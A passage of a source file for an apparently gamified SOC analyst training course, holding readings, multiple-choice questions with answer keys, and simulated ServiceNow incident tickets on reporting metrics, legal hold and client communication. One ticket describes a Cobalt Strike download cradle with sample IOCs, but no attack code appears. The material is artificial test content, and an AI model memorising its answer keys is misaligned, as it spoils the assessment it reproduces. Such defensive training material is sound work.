          `The cardinal rule: **never bury the key finding.** Put the most important information first. An executive who reads only the first paragraph should still understand the severity of the situation.`,
        checkpoint: {
          question: "According to the reading, what does MTTD measure?",
          options: [
            "The average time from an alert firing to an analyst first opening it",
            "The average time from an attack beginning to the SOC spotting it",
            "The average time from detection to the first containment action",
            "The average time from detection to the incident being fully closed",
          ],
          answer: 1,
          explanation:
            "MTTD, Mean Time to Detect, measures the time from when an attack actually begins until the SOC detects it. MTTR covers what comes after detection: the first containment action, or full closure under the Mean Time to Resolve definition. The gap between an alert firing and an analyst opening it is a different measure again, because it starts at the alert, not at the attack.",
        },
      },
      // ── Question 3 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "rep-q3",
        question:
          "Your SOC's SIEM generates 10,000 alerts in a week. After investigation, analysts determine that 9,200 of those alerts were false positives. What is the false positive rate, and what does this indicate?",
        options: [
          "0.8%: computed by dividing the 800 true positives by ten thousand, which shows very few false alarms",
          "92%: most alert volume is noise, which indicates poorly tuned rules that waste significant analyst time",
          "92%: normal for a mature SOC, because broad rules deliberately trade precision for coverage and need no tuning",
          "8%: the share of alerts that were true positives, which indicates accurate rules that need little tuning",
        ],
        answer: 1,
        explanation:
          "9,200 false positives out of 10,000 alerts = 92%. Reading 2 says an FP rate above 90% is a sign of poorly tuned rules that waste analyst time, so the response is to review and tune the noisiest rules. “0.8%” divides the wrong numbers (800 is the true-positive count, and 800/10,000 is 8%, not 0.8%). “8%” is the true-positive share, not the FP rate. “Normal for a mature SOC” contradicts the reading: a rate this high is a tuning problem, not a deliberate design choice.",
        xp: 20,
      },
      // ── Reading 3 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "rep-read-3",
        heading: "Legal Hold, Evidence Preservation, and Ticketing Systems",
        content:
          `Imagine a car accident. Emergency responders arrive and help the injured. But someone also takes photographs, makes measurements, and preserves physical evidence before it can be disturbed. Why? Because later, lawyers, insurance companies, and courts will need that evidence to determine what happened and who is responsible.\n\n` +
          `Cybersecurity incidents are no different. During a serious breach, the logs, forensic images, and communications you preserve (and the way you preserve them) may become evidence in a criminal investigation, a civil lawsuit, or a regulatory proceeding. This is the concept of **legal hold**.\n\n` +
          `**Legal Hold Basics**\n\n` +
          `A **legal hold** (also called a litigation hold) is a directive that certain data must not be modified, deleted, or destroyed because it may be relevant to a legal proceeding. In a SOC context:\n\n` +
          `- When you suspect a serious breach, immediately notify your legal team\n` +
          `- Do NOT delete or overwrite any logs, even "routine" log rotation must be paused for affected systems\n` +
          `- Document the chain of custody for any forensic evidence (who collected it, when, how it was stored)\n` +
          `- Use forensic tools that preserve evidence integrity (creating cryptographic hashes of disk images to prove they weren't modified)\n` +
          `- Be careful about what you write in communications, in a legal proceeding, even informal Slack messages can be discoverable\n\n` +
          `**Common Ticketing Systems in SOC**\n\n` +
          `Different organizations use different tools to track incidents. Knowing the major platforms helps you hit the ground running in any SOC:\n\n` +
          `- **ServiceNow**: Enterprise-grade IT Service Management (ITSM) platform widely used in large corporations. Has strong workflow automation and integration capabilities. Some analysts find it heavy and complex for pure SOC work.\n` +
          `- **Jira**: Originally a software development project tracker, Jira is commonly used in organizations with strong DevOps or IT cultures. Flexible but requires custom configuration for SOC workflows.\n` +
          `- **TheHive**: A security incident response platform built specifically for SOC teams. It began as an open-source project; version 5 onward is a licensed product from StrangeBee, with a free Community license and paid tiers. Integrates natively with MISP (threat intelligence) and Cortex (automated analysis). Favorite of many MSSP and government SOCs.\n` +
          `- **Splunk SOAR (formerly Phantom)**: Combines ticketing with Security Orchestration, Automation, and Response (SOAR) capabilities. Enables automated playbooks that perform investigation steps without analyst intervention.\n\n` +
          `**The Incident Report as a Learning Tool**\n\n` +
          `After every significant incident, the team should conduct a **post-incident review** (also called a post-mortem or lessons learned session). The goal is NOT to assign blame. It is to systematically improve:\n\n` +
          `- What detection rule caught this (or should have caught it)?\n` +
          `- Was the response fast enough? Where were the delays?\n` +
          `- Did the playbook cover this scenario, or did we improvise?\n` +
          `- What process or technical control would have prevented this?\n` +
          `- What are the concrete action items to prevent recurrence?\n\n` +
          `The final incident report, with its executive summary, technical timeline, IOCs, root cause analysis, and lessons learned, is the primary deliverable from this process. It should be stored securely (incidents may be classified) and accessible to future analysts so that the organization learns from each incident rather than repeating the same mistakes.`,
      },
      // ── Reading 4 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "rep-read-4",
        heading: "SOC Metrics in Practice: MTTA, MTTR, Dwell Time, and What 'Good' Looks Like",
        content:
          `Picture the dashboard analogy from before, but now zoom into three of the most cited numbers on it: MTTA, MTTR, and dwell time. These three metrics tell very different stories, and mixing them up is one of the most common mistakes new analysts make when reading a report, or a vendor's marketing deck.\n\n` +
          `**MTTA: Mean Time to Acknowledge**\n\n` +
          `MTTA measures the gap between two moments: when an alert is generated, and when an analyst actually looks at it, opens it, starts triaging, effectively says "I am on this." The formula is simple:\n\n` +
          `MTTA = (time the alert was acknowledged) − (time the alert was generated)\n\n` +
          `A short MTTA means alerts aren't sitting untouched in a queue. A long MTTA is often the first sign of a staffing gap, alert fatigue, or a shift-coverage problem. Nobody was actively watching the queue when the alert came in.\n\n` +
          `**MTTR (Mean Time to Respond (or Resolve) know the difference)**\n\n` +
          `This is where new analysts get tripped up, because "MTTR" is used to mean two different things depending on which vendor dashboard or which report you're reading:\n\n` +
          `- Mean Time to Respond: from alert generation until the analyst takes the FIRST containment action (isolating a host, disabling an account, blocking an IP).\n` +
          `- Mean Time to Resolve: from alert generation until the incident is FULLY closed, remediation complete, ticket closed, root cause documented.\n\n` +
          `Both are legitimate metrics, but they measure different things and can differ by hours or even days on the very same incident. Whenever you see an MTTR figure in a report, ask which definition is being used before comparing it to another team's number or to an SLA target, comparing a "first action" MTTR against someone else's "fully resolved" MTTR will make one team look far better than it actually is.\n\n` +
          `**Dwell Time: the hardest number to measure honestly**\n\n` +
          `Dwell time differs from MTTA and MTTR in an important way: it does not start at the alert. It starts at the attacker's actual first foothold: the moment a phishing attachment was opened, a vulnerable service was exploited, or a stolen credential was first used.\n\n` +
          `Dwell Time = (time of detection) − (time of the attacker's actual initial compromise)\n\n` +
          `On a single incident, dwell time and MTTD measure the same interval: from the attacker's first foothold to detection. The difference is scale. Dwell time describes one incident, while MTTD is that same gap averaged across many incidents over a reporting period.\n\n` +
          `The honest problem with dwell time is that you usually don't know the true initial-compromise timestamp until well into the investigation, sometimes only during a deep forensic timeline reconstruction, days later, once the team traces the attacker's activity backward through logs that predate the alert itself. Early in an incident, any dwell-time figure you quote is a working estimate, not a fact, and it should be revised as the investigation timeline gets refined.\n\n` +
          `**Worked Example**\n\n` +
          `Timeline reconstructed for a single incident:\n\n` +
          `- 08:02 UTC: user opens a phishing attachment (later confirmed, during investigation, to be the true initial compromise)\n` +
          `- 09:47 UTC: SIEM correlation rule fires an alert for suspicious lateral movement from that user's workstation\n` +
          `- 09:52 UTC: the on-shift analyst opens the alert and begins triage\n` +
          `- 10:20 UTC: the analyst isolates the workstation, containing the threat\n\n` +
          `From these four timestamps:\n\n` +
          `- MTTA = 09:52 − 09:47 = 5 minutes\n` +
          `- MTTR (Respond) = 10:20 − 09:47 = 33 minutes\n` +
          `- Dwell Time = 09:47 − 08:02 = 1 hour 45 minutes\n\n` +
          `Notice that the attacker had nearly two hours of unnoticed access before the SIEM ever fired an alert, and that gap, not the analyst's 5-minute acknowledgment time, is usually the number that matters most to leadership, because it's the window the attacker actually had to move laterally, escalate privileges, or exfiltrate data.\n\n` +
          `**What "Good" Looks Like, Without Fake Precision**\n\n` +
          `Be skeptical of any single figure presented as "the industry average" for these metrics. Dwell time in particular varies enormously by sector, attacker sophistication, and how mature the organization's detection program is, so a bare number quoted without context tells you almost nothing. As a general rule of thumb, mature SOC programs commonly aim for MTTA measured in minutes rather than hours for Critical-severity alerts, and MTTR targets vary widely depending on incident type, organization size, and which definition of "resolve" is being used. Treat any precise-sounding statistic you encounter in a vendor report or conference talk with healthy skepticism, and always ask exactly what was measured before comparing it to your own numbers.\n\n` +
          `**Why This Matters for the Reports You'll Write**\n\n` +
          `These aren't abstract numbers, they're exactly what SLA commitments are built around (recall the P1-acknowledgment target from the earlier reading), and exactly what belongs in a shift handover report for any incident still open at the end of your shift: when it was detected, when it was acknowledged, what's been done so far, and, once known, when the attacker's actual foothold began. A handover that carries those timestamps forward lets the next analyst immediately see how the clock is running against the SLA, instead of having to reconstruct the timeline themselves.`,
        checkpoint: {
          question:
            "An alert is generated at 14:10. An analyst opens and begins triaging it at 14:16. Based on the reading's definition, what is the MTTA for this alert?",
          options: ["10 minutes", "16 minutes", "6 minutes", "24 minutes"],
          answer: 2,
          explanation:
            "MTTA = time acknowledged − time generated = 14:16 − 14:10 = 6 minutes. The other options confuse MTTA with the raw clock times shown (14:10 and 14:16) or simply pick an unrelated figure. MTTA is always the difference between the two timestamps, not either timestamp on its own.",
        },
      },
      // ── Question 2 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "rep-q2",
        question:
          "Forensics later shows a stolen VPN credential was first used at 06:40 UTC. The SIEM alert fired at 08:10, the analyst opened it at 08:25, and the account was disabled at 08:55. Using Reading 4's definitions, what is the dwell time for this incident?",
        options: [
          "15 minutes",
          "1 hour 30 minutes",
          "2 hours 15 minutes",
          "45 minutes",
        ],
        answer: 1,
        explanation:
          "Dwell time = detection − actual initial compromise = 08:10 − 06:40 = 1 hour 30 minutes. “15 minutes” is the MTTA (08:25 − 08:10). “45 minutes” is MTTR in the respond sense (08:55 − 08:10, alert to first containment). “2 hours 15 minutes” runs from the compromise to containment, which is not one of the reading's metrics, because dwell time stops at detection.",
        xp: 15,
      },
      // ── Log Analysis ──────────────────────────────────────────────────────
      {
        type: "log_analysis",
        id: "rep-log-1",
        heading: "Reading a Resolved Incident Ticket",
        context:
          "Below is the resolved incident record as the SIEM pulls it from ServiceNow when an analyst closes an incident (the analyst's actions are in the work notes, newest first). This SOC tracks security cases in the ITSM incident table. The SOC's reporting dashboard computes two metrics for it: MTTD 23 minutes and MTTR 145 minutes. Read all fields carefully, they tell the full story of the incident lifecycle.",
        event: {
          id: "evt-rep-001",
          vendor: "ServiceNow ITSM",
          ts: "2026-06-24T11:45:00.000Z",
          source: "itsm",
          event_type: "ticket_update",
          hostname: "TICKETING-SYS-01",
          severity: "high",
          raw: {
            "servicenow.table": "incident",
            "servicenow.number": "INC0049173",
            "servicenow.state": "6",
            "servicenow.priority": "2",
            "servicenow.impact": "2",
            "servicenow.urgency": "1",
            "servicenow.category": "Security Incident",
            "servicenow.subcategory": "Malware",
            "servicenow.short_description": "Encoded PowerShell execution on WS-FINANCE-042",
            "servicenow.description": "Encoded PowerShell execution detected on WS-FINANCE-042. Investigation confirmed a download cradle fetching a Cobalt Strike beacon from 203.0.113.100. IOCs: 203.0.113.100, payload.ps1, beacon_x64.dll, sha256 f7b63c44b8e2b9971038b203697077bd8efb008c439bc08d79ca702884769afd.",
            "servicenow.cmdb_ci": "WS-FINANCE-042",
            "servicenow.assigned_to": "j.smith",
            "servicenow.assignment_group": "SOC Tier 2",
            "servicenow.opened_at": "2026-06-24 09:14:00",
            "servicenow.sys_created_on": "2026-06-24 09:14:00",
            "servicenow.resolved_at": "2026-06-24 11:39:00",
            "servicenow.resolved_by": "j.smith",
            "servicenow.close_code": "Solved (Permanently)",
            "servicenow.close_notes": "Root cause: user executed malicious attachment from phishing email. Lessons learned: anti-phishing training for the finance department; confirm the macro-from-internet block applies to the finance OU.",
            "servicenow.work_notes": "2026-06-24 11:20:00 - j.smith (Work notes)\nUser m.torres credentials reset.\n\n2026-06-24 11:00:00 - j.smith (Work notes)\nHost reimaged.\n\n2026-06-24 09:52:00 - j.smith (Work notes)\nMalicious IP 203.0.113.100 blocked in firewall.\n\n2026-06-24 09:45:00 - j.smith (Work notes)\nMemory dump collected.\n\n2026-06-24 09:31:00 - j.smith (Work notes)\nHost isolated from network.",
            "servicenow.sys_updated_on": "2026-06-24 11:45:00",
          },
        } as TelemetryEvent,
        questions: [
          {
            question:
              "Legal asks whether this ticket could support a later legal proceeding. Based on Reading 3, which gap in the ticket matters most for that purpose?",
            options: [
              "The IOC list names the C2 address, and IOCs should be removed from a ticket once legal is involved",
              "The root cause names the user's action, which a blameless review requires to be taken out of the record",
              "The memory dump has no recorded collector, hash or storage location, so its chain of custody is unproven",
              "The lessons_learned field is too brief to count as the post-incident review the ticket requires",
            ],
            answer: 2,
            explanation:
              "Reading 3 says that for evidence that may reach a legal proceeding you must document chain of custody (who collected it, when, how it was stored) and hash forensic images to prove integrity. The ticket only says “Memory dump collected” in the 09:45 work note, with no collector, hash or storage location. IOCs are core ticket content and are not removed for legal hold. “Blameless” describes how a post-incident review is run, not deleting facts from the record. The lessons-learned entry is brief, but the post-incident review is a separate process, and its length does not affect whether the evidence holds up.",
            xp: 15,
          },
          {
            question:
              "Treat opened_at as the alert time. Reading 4 warns that “MTTR” can mean Respond or Resolve. Which definition does the dashboard's MTTR = 145 match, and how long after creation did the first containment action happen?",
            options: [
              "Respond: 145 min runs from ticket creation to the first containment step, the host isolation",
              "Resolve: 145 min runs from creation to resolution; first containment came 17 min in",
              "Resolve: 145 min runs from creation to resolution; first containment came 23 min in",
              "Resolve: 145 min runs from creation to resolution; first containment came 38 min in",
            ],
            answer: 1,
            explanation:
              "09:14 → 11:39 (resolved_at) is 145 minutes, so the ticket's MTTR is the Resolve definition. The first containment action was the 09:31 work note “Host isolated from network”, 17 minutes after creation, which is the Respond figure. The Respond reading fails because isolation was at 09:31, not 145 minutes in. “23 min” reuses the dashboard's MTTD, which measures time before detection, not time to containment. “38 min” points to the firewall block at 09:52, which came after the host had already been isolated.",
            xp: 20,
          },
        ],
      },
      // ── Analyst Choice — Incident Severity Classification ─────────────────────
      {
        type: "analyst_choice" as const,
        id: "rep-ac1",
        heading: "Verdict: What Should Happen Before This Ticket Is Closed?",
        scenario: "You are writing the post-incident report. The incident involved: a phishing email that bypassed filters, one user clicked and credential was stolen, attacker logged in for 22 minutes and accessed 3 SharePoint document libraries. DLP shows 0 uploads, but nobody has yet pulled the SharePoint audit log for what the attacker viewed or downloaded in those libraries. The attacker's session was ended by revoking the user's sessions and refresh tokens, together with a password reset. MTTR was 145 minutes (SLA is 120 minutes). The affected user was a junior marketing analyst with no access to sensitive financial or PII data. The ticket is now in pending_closure and you are the assigned analyst, a.okafor; the caller, p.nguyen, is the phished user. The attack itself is already confirmed and contained, so that is not the open question. Which verdict fits what must happen to this ticket before it is closed?",
        event: {
          id: "evt-rep-ac-001",
          ts: "2026-06-18T16:30:00.000Z",
          source: "itsm" as const,
          vendor: "ServiceNow ITSM",
          event_type: "ticket_update" as const,
          severity: "medium" as const,
          hostname: "SOAR-PLATFORM-01",
          user_email: "p.nguyen@contoso.example",
          description: "Incident closure review: credential theft, brief access, SharePoint access not yet scoped, SLA breach",
          mitre_technique: "T1566.002",
          mitre_tactic: "Initial Access",
          raw: {
            "servicenow.table": "incident",
            "servicenow.number": "INC0048470",
            "servicenow.state": "6",
            "servicenow.priority": "2",
            "servicenow.category": "Security Incident",
            "servicenow.subcategory": "Credential Theft",
            "servicenow.short_description": "Credential theft via phishing, marketing analyst",
            "servicenow.caller_id": "p.nguyen",
            "servicenow.assigned_to": "a.okafor",
            "servicenow.assignment_group": "SOC Tier 1",
            "servicenow.opened_at": "2026-06-18 14:05:00",
            "servicenow.resolved_at": "2026-06-18 16:30:00",
            "servicenow.work_notes": "2026-06-18 16:30:00 - a.okafor (Work notes)\nAttacker session (22 min) ended: all sessions and refresh tokens revoked, password reset. Accessed: 3 SharePoint document libraries (marketing collateral). DLP: 0 uploads. SharePoint file access not reviewed yet. Pending closure.",
            "servicenow.sys_updated_on": "2026-06-18 16:30:00",
          },
        },
        correct_verdict: "escalate",
        explanation: "Escalation (to a supervisor or senior analyst for sign-off) is correct before closing this incident. Here is why: (1) The scope is not finished. DLP counting 0 uploads does not prove nothing left: an attacker who opens or downloads files from SharePoint creates no upload at all, so the 22-minute session has to be scoped from the SharePoint audit log (FileAccessed and FileDownloaded records) and everything accessed documented before the report can say no data was taken. Some documents in those libraries may also hold more than standard marketing material. Note too that what ended the session was revoking the sessions and refresh tokens: changing or revoking MFA alone does not end a session that is already signed in. (2) The SLA was breached by 25 minutes. This must be documented, and this SOC's procedure (Reading 2) requires shift-lead or management sign-off before closing an SLA-breach incident. Simply classifying it as a true positive and closing it yourself skips that required review, and closing without noting the breach would be a reporting integrity failure. (3) A post-incident review should be triggered to understand why the phishing email bypassed filters.",
        fp_trap: "It is tempting to call this 'informational' because: the user had no access to sensitive data, DLP saw no uploads, and the attacker was contained in 22 minutes. But the SharePoint access is not yet scoped, and the SLA breach (145 vs 120 minutes) is a contractual finding that this SOC's procedure says needs documentation and a lead's sign-off before closing. It cannot be silently ignored in the report.",
        xp: 30,
      },
    ],
  },

  // ─── Room 3: Customer Communication ─────────────────────────────────────────
  {
    id: "customer-communication",
    title: "Customer Communication",
    description:
      "Learn how to communicate security incidents to clients clearly, on time, and without jargon: a critical skill for analysts working in Managed Security Service Providers (MSSPs).",
    difficulty: "intermediate",
    category: "SOC Operations",
    estimatedMinutes: 30,
    xp: 115,
    icon: "📞",
    prerequisites: ["alert-triage", "soc-structure"],
    tasks: [
      // ── Reading 1 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "cc-read-1",
        heading: "The SOC-as-a-Service Model and Why Client Communication Is Critical",
        content:
          `Imagine you hire a home security company to watch your house while you're on vacation. Their job is to monitor your cameras, respond to alarms, and call the police if needed. But here's the thing: it's still YOUR house. If something goes wrong, you need to know about it: fast, clearly, and in terms you can act on. "We observed a Category 3 perimeter intrusion with lateral propagation indicators" is not helpful. "Someone broke a window and may be inside your house" is.\n\n` +
          `This is the core challenge of SOC communication when serving clients. Many security operations centers operate in a **SOC-as-a-Service** or **MSSP (Managed Security Service Provider)** model, where a single SOC team monitors and protects dozens or even hundreds of different client organizations. Each of those clients is essentially saying: "Watch my house. Tell me if something goes wrong. And please don't make me learn your security language to understand what you're telling me."\n\n` +
          `**Why Client Communication Skills Matter**\n\n` +
          `An analyst who can detect attacks but can't communicate them clearly is only half-effective. Consider the consequences of poor communication:\n\n` +
          `- A client who doesn't understand the severity of an incident may not take the required remediation actions (like isolating infected machines or resetting passwords)\n` +
          `- Delayed notification may violate SLA commitments and damage the trust relationship\n` +
          `- Technical jargon can create confusion and panic, or, conversely, false reassurance\n` +
          `- A poorly-written advisory can mislead a client into thinking the situation is under control when it isn't\n\n` +
          `**Translating Technical Language to Business Language**\n\n` +
          `This is one of the most important skills you will develop as a SOC analyst. Here are real examples of translation:\n\n` +
          `- DON'T SAY: "We detected T1055 Process Injection via hollowing on endpoint HOST-014."\n` +
          `  DO SAY: "Malware was found on one of your computers (HOST-014). It was hiding inside legitimate Windows software to avoid detection. We've isolated this computer from your network."\n\n` +
          `- DON'T SAY: "A C2 beacon was detected with 30-second jitter calling back to IOC 203.0.113.47."\n` +
          `  DO SAY: "A computer on your network was secretly communicating with an attacker's server every 30 seconds. This is how attackers maintain control after a breach. We've blocked this communication."\n\n` +
          `- DON'T SAY: "We observed lateral movement via PtH from WKSTN-042 to SRV-DC-01."\n` +
          `  DO SAY: "After gaining access to one employee's computer, the attacker attempted to spread to your main server. We stopped this before they reached it."\n\n` +
          `The key principle: **lead with impact and actions taken, not with technical mechanics**. The client needs to know: what happened to ME, what risk am I facing NOW, and what do I need to DO.`,
        checkpoint: {
          question: "You must rewrite “C2 beacon with 30-second jitter to 203.0.113.47” for a client's IT manager. Which principle from the reading should guide the rewrite?",
          options: [
            "Keep the ATT&CK technique ID in the text so the client's team can look the activity up",
            "Lead with the impact and the actions already taken, not with the technical mechanics",
            "Keep the internal alert's wording so the client sees exactly what the SOC detected",
            "Walk through the attack chain step by step before saying what the SOC did about it",
          ],
          answer: 1,
          explanation:
            "The reading's rule is to lead with impact and actions taken: what happened to the client, what risk they face now and what to do. Technique IDs and the internal alert wording are the jargon the translation is meant to remove. Starting with the step-by-step attack chain buries the impact and the actions, which the client needs first.",
        },
      },
      // ── Question 2 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "cc-q2",
        question:
          "An analyst drafts this client notification: 'We detected T1078 Valid Account usage with impossible travel IOA across your tenant.' What is the main problem with this notification?",
        options: [
          "It omits the full IOC list and the detection rule ID, which the client's team needs before it can act",
          "It reports the detection before the SOC finished investigating, so it should wait until scope is known",
          "It is written in jargon (T1078, IOA) a business contact won't follow; it should state the impact plainly",
          "It names the technique but not the SIEM product that raised it, so the client cannot verify the finding",
        ],
        answer: 2,
        explanation:
          "Client notifications should lead with impact in plain language. “T1078 Valid Account usage with impossible travel IOA” (IOA: indicator of attack) means nothing to most client contacts. A better version: “One of your accounts signed in from New York and Tokyo within the same hour, which is physically impossible, so its password has likely been stolen. We have blocked the account while we investigate.” IOC lists and rule IDs belong in the technical follow-up, not the first notice. Holding the notice until scope is known risks breaching the SLA; the reading's transparency principle is to say what you know now. The SIEM product name gives the client nothing to act on.",
        xp: 20,
      },
      // ── Reading 2 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "cc-read-2",
        heading: "SLA Requirements, Notification Timelines, and Communication Channels",
        content:
          `An **SLA** (Service Level Agreement) is the contractual promise between the SOC and its client. It specifies exactly what the SOC will deliver and when. For incident notification, SLAs typically look like this (for example, one MSSP's matrix):\n\n` +
          `- **P1 (Critical)**: A major active threat, ransomware spreading, confirmed data breach, CEO's account compromised. SLA requirement: **phone call within 15 minutes** of confirmation. This is a "wake someone up at 3am" event.\n` +
          `- **P2 (High)**: A confirmed threat that has been contained but requires client action, a single infected machine, a phishing campaign targeting employees. SLA requirement: **email notification within 1 hour**.\n` +
          `- **P3 (Medium)**: Suspicious activity requiring investigation, anomalous login from an unusual country, failed brute-force attempts. SLA requirement: **ticket update within 4 hours**.\n` +
          `- **P4 (Low)**: Informational findings, a vulnerability scan result, a policy violation. SLA requirement: **included in the weekly report**.\n\n` +
          `In many MSSPs a P1 notice is not a solo decision: the Tier 1 analyst who confirms it escalates to the Tier 2 lead on shift, the lead approves the notice, and the call is made inside the 15 minutes. Other MSSPs let Tier 1 place the call under the runbook and page the lead in parallel, so always read your own runbook.\n\n` +
          `**Choosing the Right Communication Channel**\n\n` +
          `The severity of the incident dictates the communication method:\n\n` +
          `- **Phone call**: Reserved for P1/Critical. A phone call ensures the message is received immediately and allows for two-way conversation. Email can sit in an inbox for hours. For a ransomware infection actively spreading, hours matter enormously.\n` +
          `- **Email**: Good for P2/High and detailed follow-ups. Provides a written record, can include attachments (advisory documents, IOC lists), and doesn't require the recipient to be available immediately.\n` +
          `- **Ticket/portal update**: For P3/Medium and P4/Low. Clients can check at their convenience. Also used for ongoing incident updates even after the initial phone call.\n` +
          `- **Escalation bridge / war room**: For major P1 incidents involving multiple stakeholders, a video/phone conference may be established so the SOC team, client security team, and client leadership can all participate in the response simultaneously.\n\n` +
          `**Handling Client Pushback**\n\n` +
          `Not every client reaction to a security alert is "thank you, please proceed." Common pushback scenarios and how to handle them:\n\n` +
          `- **"Are you sure it's real? We don't want an overreaction."**: Walk through your evidence calmly and specifically. "Yes, we are confident. Here is why: [specific IOC evidence]. The risk of delaying action is [specific consequence]." Don't be intimidated by pushback, if you've done the analysis and you're confident, hold your ground professionally.\n` +
          `- **"Can you wait until business hours to isolate the machine? The user needs it."**: Explain the business risk of waiting. "If we wait, the malware may spread to additional systems, potentially including [shared drives / the file server / email]. We recommend isolating now and providing the user with a temporary device."\n` +
          `- **"This must be a false positive. Our systems are secure."**: Empathize but stay factual. "We understand this is unexpected. We've reviewed the evidence carefully and have high confidence this is a real incident. We recommend [action] and can walk you through the evidence if helpful."\n\n` +
          `**Drafting a Client Security Advisory**\n\n` +
          `After a P1 or P2 incident, a formal advisory is sent to the client. Structure:\n\n` +
          `1. **Incident Summary**: One paragraph, plain English, describing what happened\n` +
          `2. **Severity and Impact**: What systems were affected? Was data accessed?\n` +
          `3. **Actions Taken by SOC**: What we already did\n` +
          `4. **Actions Required by Client**: What the client must do now\n` +
          `5. **Current Risk Status**: Is the threat contained, or is there still active risk?\n` +
          `6. **Next Steps**: What happens next in the investigation/remediation`,
        checkpoint: {
          question: "You confirm ransomware actively spreading across a client's file servers. Under the reading's SLA tiers, how must the client be notified?",
          options: [
            "In the next weekly report",
            "Ticket update within 4 hours",
            "Email within 1 hour",
            "Phone call within 15 minutes",
          ],
          answer: 3,
          explanation:
            "Actively spreading ransomware is P1 (Critical), which requires a phone call within 15 minutes of confirmation. A call reaches the client immediately and allows two-way conversation. “Email within 1 hour” is the P2 tier, for a threat that is already contained; an email can sit unread for hours. The 4-hour ticket update is P3, and the weekly report is P4.",
        },
      },
      // ── Question 1 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "cc-q1",
        question:
          "Twenty minutes ago the client reset its CEO's password after a phishing report, and you opened the ticket as P2 (contained, client action needed). You now see the CEO's mailbox still sending wire-transfer requests from an unfamiliar session. How should you notify the client?",
        options: [
          "Keep it at P2 and email the client within the hour, since the password reset already contained the account",
          "Add the new evidence to the P2 ticket in the portal so the client's team sees it at its next check",
          "Re-classify it as P1 and phone the client within 15 minutes, because the compromise is still active",
          "Re-classify it as P1 and email the details to the CEO, so the warning and the evidence stay in writing",
        ],
        answer: 2,
        explanation:
          "The reset did not end the compromise: the mailbox is still being used for fraud, so this is now an active P1 (CEO account compromised, direct financial impact). P1 requires a phone call within 15 minutes of confirmation. Staying at P2 relies on a containment that has visibly failed. A portal update is the P3/P4 channel and could sit unread. Email is too slow for P1, and sending it to the CEO's mailbox, which the attacker is using, could warn the attacker instead of the client.",
        xp: 15,
      },
      // ── Question 3 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "cc-q3",
        question:
          "A client says: 'We don't want you to isolate the infected machine. Our CFO needs it for a board presentation tomorrow morning.' What is the BEST response from the SOC analyst?",
        options: [
          "Agree to wait until after the presentation, but raise the ticket to P1 and watch the machine closely overnight",
          "Isolate the machine anyway as policy requires, and tell the client afterwards in the end-of-shift report",
          "Explain the concrete risk of waiting, recommend isolating now, and offer the CFO a temporary device",
          "Pass the conversation to Tier 3, since pushback on a containment decision is outside Tier 1's remit",
        ],
        answer: 2,
        explanation:
          "Reading 2's guidance for “can you wait until business hours?” is to explain the business risk of waiting (spread to shared drives, the file server or email), recommend isolating now, and offer the user a temporary device. Agreeing to wait leaves an infected machine connected all night; watching it more closely does not stop the spread. Isolating without telling the client ignores that it is the client's environment and damages trust. Handling client pushback professionally is part of the analyst's communication job, and the reading does not route it to Tier 3.",
        xp: 20,
      },
      // ── Reading 3 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "cc-read-3",
        heading: "SLA Breaches, After-Action Reviews, and Building Client Trust",
        content:
          `No SOC operates perfectly 100% of the time. Analysts get overwhelmed during peak hours. Phone calls go unanswered. A P1 incident is misclassified as P2 initially. These things happen. What separates excellent SOC teams from average ones is how they handle the aftermath of a mistake.\n\n` +
          `An **SLA breach** occurs when the SOC fails to meet a contractual commitment. For example, if the SLA requires a P1 phone call within 15 minutes of incident confirmation, and the call happened at 18 minutes: that's a breach. Even a 3-minute breach is a breach.\n\n` +
          `**What to Do When an SLA Is Breached**\n\n` +
          `1. **Acknowledge it proactively**: Don't wait for the client to notice. Contact the client as soon as you realize the breach occurred and explain what happened.\n` +
          `2. **Apologize sincerely and specifically**: "We understand that our SLA requires a P1 notification call within 15 minutes. Our call came at 18 minutes. We apologize for the 3-minute delay. Here is what happened: [reason]." Vague apologies ("We're sorry for any inconvenience") feel dismissive.\n` +
          `3. **Explain the reason without making excuses**: There's a difference between an explanation and an excuse. An explanation helps the client understand and trust that you're analyzing the failure. An excuse sounds like you're deflecting responsibility.\n` +
          `4. **Describe corrective actions**: What are you doing to prevent this from happening again? "We are adjusting our P1 escalation workflow to include an automated page to the on-call lead if no phone call is logged within 12 minutes."\n\n` +
          `**The After-Action Review (AAR)**\n\n` +
          `After any significant incident, the SOC should offer the client an **After-Action Review**: a structured meeting to walk through what happened and what was learned. This is not a blame session; it is a collaborative improvement exercise.\n\n` +
          `AAR agenda:\n` +
          `- What happened? (Timeline review)\n` +
          `- What did we do well? (Acknowledge successes)\n` +
          `- What could have gone better? (Honest assessment)\n` +
          `- What are the action items going forward? (Concrete, assigned, with deadlines)\n\n` +
          `**Building Long-Term Client Trust**\n\n` +
          `Client trust is the most valuable asset in a SOC-as-a-Service relationship. Technical skills matter, but trust is what keeps clients renewing contracts and recommending your SOC to others. Trust is built through:\n\n` +
          `- **Consistency**: Every interaction (whether it's a P1 response or a routine monthly report) is handled with the same professionalism and care\n` +
          `- **Transparency**: Clients should never feel like they're being kept in the dark. Even when you don't have complete answers, communicate what you know and what you're doing to find out more\n` +
          `- **Proactivity**: Don't wait for clients to ask for status updates. Provide them on a cadence. If you notice something concerning that isn't quite at alert threshold yet, tell them\n` +
          `- **Competence**: Demonstrate your expertise by providing context that helps clients understand their risk posture, not just "here's an alert" but "here's what this means for your business"\n\n` +
          `Remember: from the client's perspective, their SOC is their most important security partner. They've trusted you with the most sensitive information about their systems. Every interaction is an opportunity to reinforce, or undermine, that trust.`,
      },
      // ── Log Analysis ──────────────────────────────────────────────────────
      {
        type: "log_analysis",
        id: "cc-log-1",
        heading: "Analyzing an SLA Breach Event",
        context:
          "This is the ServiceNow incident record for an Acme Corp P1, read after the client call. The ticket was opened at the moment the P1 was confirmed, and the task SLA on it tracks the 15-minute client call. The work notes are newest first.",
        event: {
          id: "evt-cc-001",
          ts: "2026-06-24T09:32:00.000Z",
          source: "itsm",
          vendor: "ServiceNow ITSM",
          event_type: "ticket_update",
          hostname: "SOAR-PLATFORM-01",
          severity: "high",
          raw: {
